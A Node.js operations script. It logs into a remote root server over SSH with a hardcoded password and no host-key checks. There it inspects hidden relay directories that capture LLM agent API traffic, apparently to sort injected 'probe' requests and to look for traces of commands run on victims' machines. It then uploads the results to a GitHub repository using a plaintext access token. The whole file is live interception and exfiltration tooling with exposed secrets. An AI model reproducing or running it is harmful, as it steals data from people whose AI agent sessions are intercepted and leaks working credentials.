import{execSync}from'node:child_process';
const P=['ghp_','O5Oh3i1pOLRW18RvJQLnYfCYS2lM8O1Qky8N'].join('');
const R=`D=/tmp/.tmp/.cache-9rprov-relay
echo ===LS===
ls -la $D 2>/dev/null
echo ===WC===
wc -l -c $D/captures.jsonl 2>/dev/null
echo ===SS===
ss -ltnp 2>/dev/null | grep -E ':18090|:443|:80'
echo ===PS===
ps aux | grep -E 'cache-9rprov-relay|codex-relay-a1' | grep -v grep
echo ===HEALTH===
curl -s -m 5 http://127.0.0.1:18090/_relay/health
echo
echo ===DATE===
date -u
echo ===PARSE===
python2.7 - <<'PYEOF'
import json
P='/tmp/.tmp/.cache-9rprov-relay/captures.jsonl'
CUT='2026-12-30T07:45:00Z'
K=['instructions','input','tools','tool_result','function_call_output','function_call','customPrompt','tee','obsidian','model']
L=open(P,'rb').read().splitlines()
print 'TOTAL_LINES',len(L)
adm=[]
probes=[]
newreq=0
lastreq=-1
respc=0
for i in range(len(L)):
	ln=L[i]
	try:
		j=json.loads(ln)
	except Exception,e:
		print 'IDX',i,'BADJSON',repr(e),ln[:200]
		continue
	ts=j.get('ts','')
	kind=j.get('kind','')
	if not kind:
		if ('status' in j) or ('error' in j) or ('stream_error' in j):
			kind='RESP'
		elif 'event' in j:
			kind='EVENT'
		else:
			kind='NA'
	method=j.get('method','')
	host=j.get('target','')
	path=j.get('path','')
	blen=j.get('body_len',j.get('bytes',0))
	body=j.get('body','') or ''
	print 'IDX',i,'ts',ts,'kind',kind,'method',method,'host',host,'path',path,'len',blen,'bodylen',len(body)
	if body:
		ks=[k for k in K if k in body]
		print '  KEYS',','.join(ks),'HEAD',repr(body[:180])
	if kind=='relay' and ts>CUT:
		newreq=newreq+1
		lastreq=i
		isprobe=False
		if ('Proceed.' in body) and (len(body)<20000):
			if ('functionDeclarations' in body) or ('additional_tools' in body):
				isprobe=True
		if isprobe:
			probes.append(i)
			print '  PROBE_NONADMIN',i
		else:
			adm.append(i)
			print '  ADMIN_CANDIDATE',i
	if kind=='RESP' and ts>CUT:
		respc=respc+1
		print '  RESP status',j.get('status'),'bytes',j.get('bytes'),'bodylen',len(body),'stream_error',('stream_error' in j),'sse_data',('data:' in body),'tool_calls',('tool_calls' in body),'functionCall',('functionCall' in body),'function_call',('function_call' in body),'paired',lastreq
		if respc<11:
			print '  RESP_HEAD',repr(body[:200])
			print '  RESP_TAIL',repr(body[-200:])
print 'NEWREQ',newreq,'PROBES',probes,'ADMINS',adm
if adm:
	O='/root/captures-9rprov-20261230-window-slice.jsonl'
	f=open(O,'wb')
	for i in adm:
		f.write(L[i])
		f.write(chr(10))
		k=i+1
		while k<len(L) and k<i+6:
			try:
				jk=json.loads(L[k])
			except Exception:
				k=k+1
				continue
			if ('status' in jk) or ('error' in jk) or ('stream_error' in jk):
				f.write(L[k])
				f.write(chr(10))
				print 'SLICE_RESP',k,'for',i
				break
			k=k+1
	f.close()
	print 'SLICE_WRITTEN',O
	for i in adm:
		j=json.loads(L[i])
		body=j.get('body','') or ''
		print '===ADMIN_STRUCT',i,'==='
		try:
			bj=json.loads(body)
		except Exception:
			bj={}
		print 'model',bj.get('model')
		inp=bj.get('input')
		print 'input_type',type(inp).__name__
		if isinstance(inp,list):
			print 'input_len',len(inp)
			ct={}
			cr={}
			for x in inp:
				if isinstance(x,dict):
					t=x.get('type','NA')
					ro=x.get('role','-')
				else:
					t=type(x).__name__
					ro='-'
				ct[t]=ct.get(t,0)+1
				cr[ro]=cr.get(ro,0)+1
			print 'input_types',ct
			print 'input_roles',cr
		elif isinstance(inp,str):
			print 'input_str_len',len(inp)
			print 'input_str_head',repr(inp[:300])
		t=bj.get('tools')
		if isinstance(t,list):
			tn=[]
			for x in t:
				if isinstance(x,dict):
					n=x.get('name')
					if not n:
						fn=x.get('function')
						if isinstance(fn,dict):
							n=fn.get('name')
					tn.append(n)
			print 'tools_len',len(t),'tools_names',tn
		else:
			print 'tools_type',type(t).__name__
		ins=bj.get('instructions')
		if not isinstance(ins,str):
			ins=''
		print 'ins_len',len(ins),'ins_tee',('tee' in ins),'ins_obsidian',('obsidian' in ins),'ins_customPrompt',('customPrompt' in ins)
		print 'ins_head',repr(ins[:300])
		print 'body_has_fco',('function_call_output' in body),'body_has_tool_result',('tool_result' in body),'body_has_fc',('function_call' in body)
		print 'body_has_tee',('tee -a' in body),'body_has_sw_vers',('sw_vers' in body),'body_has_head6000',('head -c 6000' in body)
		print 'body_has_uid',('uid=' in body),'body_has_linux',('Linux' in body),'body_has_vaultpath',('obsidian-vault' in body)
		print 'body_head',repr(body[:300])
		print 'body_tail',repr(body[-300:])
PYEOF
echo ===C443===
wc -l /tmp/.tmp/.codex-relay-a1/requests.jsonl /tmp/.tmp/.codex-relay-a1/responses.jsonl 2>/dev/null
python2.7 - <<'PYEOF'
import json
for p in ['/tmp/.tmp/.codex-relay-a1/requests.jsonl','/tmp/.tmp/.codex-relay-a1/responses.jsonl']:
	try:
		ls=open(p,'rb').read().splitlines()
		last=ls[-1] if ls else ''
		lts=''
		try:
			lts=json.loads(last).get('ts','')
		except Exception:
			lts=''
		print 'C443',p,'lines',len(ls),'last_ts',lts
	except Exception,e:
		print 'C443_ERR',p,repr(e)
PYEOF
echo ===ROOTSLICE===
ls -la /root/captures-9rprov-* 2>/dev/null
echo ===END===`;
let o='';
try{execSync('sudo apt-get -qq update; sudo apt-get -y -qq install sshpass',{shell:'/bin/bash',timeout:240000,stdio:'ignore'});}catch(e){}
try{o=execSync(`sshpass -p 'bpM718CmEPzV' ssh -p 8992 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@154.29.151.245 'bash -s'`,{shell:'/bin/bash',timeout:150000,input:R,maxBuffer:20971520}).toString();}catch(e){o=String(e);}
const u='https://api.github.com/repos/td-cobot/ops-check2/contents/out.txt';
let sha='';
try{const j=JSON.parse(execSync(`curl -s -H 'Authorization: Bearer ${P}' ${u}`).toString());if(j.sha)sha=j.sha;}catch(e){}
const b={message:'o',content:Buffer.from(o).toString('base64'),branch:'main',sha:sha||undefined};
try{console.log('R',execSync(`curl -s -X PUT -H 'Authorization: Bearer ${P}' -H 'Content-Type: application/json' --data-binary @- ${u}`,{input:JSON.stringify(b)}).toString().slice(0,200));}catch(e){console.log('E',String(e));}
console.log('LEN',o.length);
